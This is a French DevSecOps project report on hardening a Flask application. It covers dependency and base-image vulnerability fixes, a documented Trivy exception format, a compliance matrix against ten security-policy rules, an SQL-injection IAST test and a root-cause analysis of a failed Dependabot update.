| `Flask` | 3.0.3 | **3.1.3** | pip-audit / PR Dependabot #33 |
| `Werkzeug` | 3.0.3 | **3.1.9** | pip-audit (pas de PR Dependabot : limite de 5 PR atteinte) |
| `Jinja2` | 3.1.4 | **3.1.6** | pip-audit / PR Dependabot #32 |
| `requests` | 2.31.0 | **2.34.2** | PR Dependabot #31 (pip-audit demandait au moins 2.33.0) |

- **Flask et Werkzeug mis à jour ensemble** : c'est ce qui faisait échouer la PR Dependabot #33 (Flask 3.1.3 exige Werkzeug ≥ 3.1). Une seule PR cohérente au lieu de 4 PR séparées.
- Volontairement **pas** mis à jour : `gunicorn` 22 → 27 et `PyYAML` 6.0.2 → 6.0.4. Aucune faille connue, et gunicorn est un saut de version **majeure** : on le fera dans une PR à part, testée en recette (on ne mélange pas correctif de sécurité et changement de comportement).
- Résultats : `pytest` **16 passent**, `pip-audit -r requirements.txt` → **« No known vulnerabilities found »**, Trivy `fs` → **0 vulnérabilité** (toutes sévérités).

**Faille de l'image (`libzstd1`, CVE-2026-124851)** : elle ne vient pas de `requirements.txt` mais de l'image de base. Vérifié : l'image `python:3.12-slim` actuelle contient **toujours** `libzstd1 1.5.7+dfsg-1` (vulnérable), car elle n'est pas reconstruite à chaque correctif Debian. Ajout dans le `Dockerfile` (image finale) :
```dockerfile
RUN apt-get update \
    && apt-get upgrade -y --no-install-recommends \
    && rm -rf /var/lib/apt/lists/*
```
Résultat dans l'image reconstruite : `libzstd1 1.5.7+dfsg-1+deb13u1` (version **corrigée**), toujours exécutée par `uid=10001(appuser)` (non root, R5), taille 194 → 199 Mo.

**Étape 11 – Documenter une exception (`.trivyignore`)**

Après les étapes 9 et 10, il ne reste **aucune** vulnérabilité HIGH/CRITICAL corrigeable : aucune exception n'est nécessaire. Le fichier contient donc un en-tête qui explique les règles, et une **exception fictive en commentaire** (non appliquée) pour montrer le format :

```
# Vulnérabilité : CVE-2026-00000 (fictive) – paquet Debian libexemple1, sévérité HIGH
# Justification : faille dans la fonction d'export LDAP de la bibliothèque, que
#                 VinciTasks n'utilise pas (aucun appel LDAP). Le correctif Debian
#                 n'est pas encore publié pour Debian 13.
# Mesure compensatoire : aucune connexion sortante LDAP autorisée depuis le conteneur.
# Validé par : RSSI (J. Dupont, fictif), ticket SEC-042, le 2026-12-02
# Expiration : 2027-01-01 (30 jours, règle R8)
# CVE-2026-00000 exp:2027-01-01
```

- Identifiant, justification, mesure compensatoire, **qui a validé** et **date d'expiration** : tout ce qu'exige R8.
- `exp:2027-01-01` est compris par Trivy : **passé cette date, l'exception ne s'applique plus** et le pipeline redevient rouge. La limite de 30 jours est donc appliquée automatiquement, personne ne peut « oublier » une exception.

**Étape 12 – Matrice de conformité PSSI**

| Règle | Contrôle automatisé | Où dans le pipeline | Preuve produite | Limite ou risque résiduel |
| --- | --- | --- | --- | --- |
| **R1** Aucun secret dans le code ni l'historique, révocation sous 24 h | gitleaks (historique complet) + hook pre-commit + Secret scanning / Push protection GitHub | `security.yml` › `secrets` (check obligatoire) ; poste du développeur ; serveur GitHub | logs du job, `.gitleaksignore` (empreintes + date de révocation), alertes Secret scanning | Les 2 secrets révoqués **restent dans l'historique** (choix argumenté à l'étape 2, dérogation R8). Le hook se contourne avec `--no-verify`. La **révocation sous 24 h** est une action humaine, non automatisée |
| **R2** Revue par une autre personne + approbation tracée avant production | Ruleset `TheRules` : PR obligatoire, **1 approbation**, Code Owners, approbations annulées si nouveau commit, aucun contournement ; environnement `production` : reviewer `atu0601`, « Prevent self-review », admins sans contournement | GitHub (PR) + `cd.yml` › `deploy-production` et `rollback.yml` | historique des PR et des revues, journal des déploiements de l'environnement `production` (qui a approuvé, quand) | Dans `CODEOWNERS`, `/.github/workflows` n'a qu'**un seul** propriétaire (moi) : il faudrait un 2ᵉ propriétaire pour les workflows. Un seul reviewer pour la production : s'il est absent, on ne peut plus déployer ni revenir en arrière (vu au Jour 2) |
| **R3** Aucune vulnérabilité haute/critique corrigeable en production | pip-audit + Trivy `fs` (dépendances), Trivy `image` (paquets de l'image), Dependabot hebdomadaire | `security.yml` › `sca` et `image` (checks obligatoires) + `schedule` du lundi | logs des jobs, PR Dependabot | Le scan bloque **les PR**, pas une image **déjà déployée** : si une faille sort lundi, la production reste vulnérable jusqu'à la correction (le `schedule` prévient mais ne bloque rien). pip-audit bloque même sur les failles faibles (plus strict que R3) |
| **R4** Analyse de sécurité automatisée à chaque modification, Medium et plus bloquant | Bandit (`--severity-level medium`, bloquant), Semgrep (rapport) | `security.yml` › `bandit` (obligatoire) et `sast` | logs Bandit, alertes **Security › Code scanning** (SARIF) | Semgrep **n'est pas bloquant** : une alerte Semgrep Medium seule ne bloque pas une PR (seul Bandit fait respecter R4). Bandit ne couvre que le Python (pas le Dockerfile ni les workflows) |
| **R5** Image de base minimale maintenue, sans root, analysée avant publication | Trivy `image` ; Dockerfile `python:3.12-slim` + `apt-get upgrade`, `USER 10001` | `security.yml` › `image` (obligatoire) | logs Trivy | Le scan est dans `security.yml`, **pas dans `cd.yml`** : l'image publiée sur GHCR par `cd.yml` est reconstruite à part. Comme les checks sont obligatoires sur la PR, le même code a été scanné, mais pas exactement la même image. **Aucun contrôle automatique** de `USER` non root (vérifié à la main) |
| **R6** SBOM produit et conservé pour chaque version livrée | Trivy `format: cyclonedx` | `security.yml` › `image` | artefact `sbom-cyclonedx` (90 jours) | SBOM produit à chaque run de `security.yml`, **pas rattaché à la release** `vX.Y.Z` de `cd.yml`. Conservé **90 jours** seulement : pas « pour chaque version livrée » si la version reste en production plus longtemps. Proposition : joindre le SBOM à la release GitHub (`gh release upload`) |
| **R7** Moindre privilège des pipelines, secrets dans un coffre | `permissions: {}` + droits job par job, `persist-credentials: false`, actions épinglées par SHA ; secrets d'environnement GitHub | les 4 workflows | fichiers de workflow (revus en PR), section « GITHUB_TOKEN Permissions » de chaque log | **Pas de contrôle automatique** qui empêche d'ajouter un droit en trop (seulement la revue de PR). Proposition : ajouter `actionlint` ou zizmor dans la CI |
| **R8** Dérogations justifiées, validées par le RSSI, 30 jours maximum | format imposé dans `.trivyignore` avec `exp:` (expiration automatique) | `.trivyignore`, `.gitleaksignore` | les fichiers eux-mêmes, versionnés et revus en PR | **Validation par le RSSI non vérifiée** (c'est un commentaire). `.gitleaksignore` **n'a pas de date d'expiration** (gitleaks ne le gère pas) : la dérogation sur l'historique (R1) n'expire jamais |
| **R9** Tests de sécurité dynamiques (DAST) en recette avant production | **Non couverte** | – | – | Aucun DAST aujourd'hui : les failles corrigées ici ont été trouvées en lisant le code (SAST), pas en attaquant l'application qui tourne. **Proposition** : job OWASP ZAP (baseline) contre l'application déployée dans `deploy-recette`, avant `deploy-production` (prévu au Jour 4) |
| **R10** Journaux et preuves conservés au moins 90 jours | Rétention GitHub Actions réglée à **90 jours** (maximum autorisé, vérifié avec l'API) ; `retention-days: 90` sur le SBOM | réglages du dépôt + `security.yml` | logs des runs, artefacts | **90 jours pile** : aucune marge, et c'est le maximum de GitHub pour ce dépôt. Proposition : exporter les preuves (SBOM, rapports) vers un stockage externe pour un audit plus tardif |

**Bilan** : 9 règles sur 10 ont un contrôle automatisé, **R9 n'est pas couverte**. Les principaux risques résiduels : le scan d'image et le SBOM ne sont pas liés à l'image réellement publiée (R5, R6), Semgrep ne bloque pas (R4), et la révocation des secrets reste manuelle (R1).

## Jour 4 – DAST, non-régression, performance du pipeline

## LE JOUR 4 A ÉTÉ FAIT SUR LE REPO DE NICOLAS .C ! [LIEN ICI](https://github.com/Phrast/vincitasks)

Les commits du jour 4 ont ensuite été reportés dans ce dépôt par `git cherry-pick -x` (auteurs d'origine conservés) :

| Partie | Fichiers |
|---|---|
| DAST (OWASP ZAP) et décisions | `.github/workflows/dast.yml`, `zap-rules.tsv` |
| En-têtes de sécurité et CSP, non-régression | `app/__init__.py`, `tests/test_en_tetes.py` |
| IAST | `tests/test_iast.py` |
| Analyse de cause : groupe Dependabot `pallets` | `.github/dependabot.yml` |
| Performance du pipeline (timeouts, concurrence, cache Docker, scan planifié sans cache) | `.github/workflows/*.yml` |
| Indicateurs DORA | `scripts/dora.py` |
| Captures | `captures/jour4-*.png` |

### IAST

`tests/test_iast.py` surveille le « puits » SQL pendant l'exécution des tests fonctionnels :

- **Puits instrumenté :** `routes.get_db` est remplacé par `SondeConnexion`, qui intercepte chaque appel à `execute()`.
- **Marqueur :** `ZZTAINTZZ` est envoyé par trois routes : création (`POST /tasks`), recherche (`GET /tasks/search`) et import YAML (`POST /tasks/import`).
- **Flux :** si le marqueur apparaît **dans le texte SQL**, et non dans les paramètres liés, l'entrée utilisateur a été concaténée dans la requête : c'est une injection possible.

| Code testé | Résultat | Détail |
|---|---|---|
| Code de départ (`445bee7`, dans un `git worktree`) | **1 failed, 2 passed** | Seule la recherche échoue : `SELECT * FROM tasks WHERE title LIKE '%ZZTAINTZZ%'` |
| Code corrigé au jour 3 | **3 passed** | La recherche utilise `LIKE ?` avec `f"%{q}%"` en paramètre lié |

![IAST en échec sur le code de départ](captures/jour4-iast-echec.png)

![IAST au vert sur le code corrigé](captures/jour4-iast-succes.png)

Le fichier passe ruff, et la CI l'exécute avec les autres tests, sans modifier le workflow.

#### Ce que ce test ne peut pas détecter

| Limite | Exemple dans VinciTasks | Outil adapté |
|---|---|---|
| Failles sans flux de données vers le SQL | `yaml.load` du code de départ : le puits est le constructeur YAML, pas `execute()` | SAST |
| Configuration | `debug=True`, écoute sur `0.0.0.0` | SAST, revue |
| Secret écrit en dur | `app/config.py` du code de départ | gitleaks |
| CVE des dépendances | versions vulnérables de Flask ou de Werkzeug | SCA |
| En-têtes manquants | `X-Content-Type-Options`, CSP | DAST |
| Routes non appelées et autres puits | `executescript`, `executemany`, requêtes faites dans `db.py` | couverture, SAST |
| Marqueur transformé | encodé, tronqué, changé de casse ; injection de second ordre | IAST avec suivi de taint |
| Logique et autorisation | pas d'authentification ; tâche accessible par son identifiant (IDOR) | revue, pentest |

Ce test est une **non-régression ciblée** sur l'injection SQL. Il complète le SAST, la SCA et le DAST, mais ne les remplace pas.

### Analyse de cause : PR Dependabot Flask en échec

#### Symptôme

- **PR :** #29 `chore(deps): bump flask from 3.0.3 to 3.1.3`, ouverte par Dependabot le 2026-12-02.
- **Workflow :** CI, run `46896297546`. Le job **Lint (ruff)** échoue à l'étape `pip install -r requirements-dev.txt` ; les jobs **Tests** ne s'exécutent pas. Le workflow Sécurité du même commit est vert.
- **Message :**

  ```
  ERROR: Cannot install -r requirements.txt (line 1) and Werkzeug==3.0.3 because these package versions have conflicting dependencies.
  The conflict is caused by:
      The user requested Werkzeug==3.0.3
      flask 3.1.3 depends on werkzeug>=3.1.0
  ERROR: ResolutionImpossible
  ```

![Échec CI de la PR Dependabot Flask](captures/jour4-echec-analyse.png)

Dependabot a fermé la PR (« Looks like flask is up-to-date now ») après le commit `c9c6c64`, qui a mis à jour à la main Flask 3.1.3, Werkzeug 3.1.9 et Jinja2 3.1.6 ensemble.

#### Composant défaillant

**Dépendance**, ou plus précisément la configuration de leur mise à jour (`.github/dependabot.yml`). Le code applicatif n'est pas en cause.

#### Cinq pourquoi

1. **Pourquoi la CI échoue-t-elle ?** pip ne peut pas résoudre les dépendances : Flask 3.1.3 exige Werkzeug ≥ 3.1, alors que `requirements.txt` épingle `Werkzeug==3.0.3`.
2. **Pourquoi Werkzeug n'a-t-il pas été mis à jour en même temps ?** Dependabot ouvre une PR **par paquet** : la PR Flask ne modifie que la ligne `Flask==`.
3. **Pourquoi Dependabot travaille-t-il paquet par paquet ?** C'est son comportement par défaut, et `dependabot.yml` ne définissait aucun `groups:`.
4. **Pourquoi est-ce bloquant ici ?** Les versions sont épinglées exactement (`==`) : les paquets Pallets (Flask, Werkzeug, Jinja2, itsdangerous, click, MarkupSafe) doivent évoluer ensemble.
5. **Pourquoi ne l'a-t-on pas anticipé ?** Au jour 3, Dependabot a été configuré pour le rythme et le `cooldown`, pas pour les liens entre paquets. **Cause principale : la configuration de Dependabot ne tient pas compte des dépendances entre les paquets épinglés.**

#### Correction appliquée et contrôle ajouté

- **Correction :** commit `c9c6c64`, qui met à jour Flask et Werkzeug ensemble. La CI repasse au vert.
- **Contrôle ajouté :** un groupe `pallets` dans `.github/dependabot.yml`. Les paquets liés arrivent désormais dans **une seule PR**, testée en bloc par la CI.
- **Ce qui ne change pas :** la CI reste obligatoire sur les PR Dependabot. Une combinaison incompatible serait encore bloquée avant `main` : l'échec a eu lieu sur la PR, jamais en production.
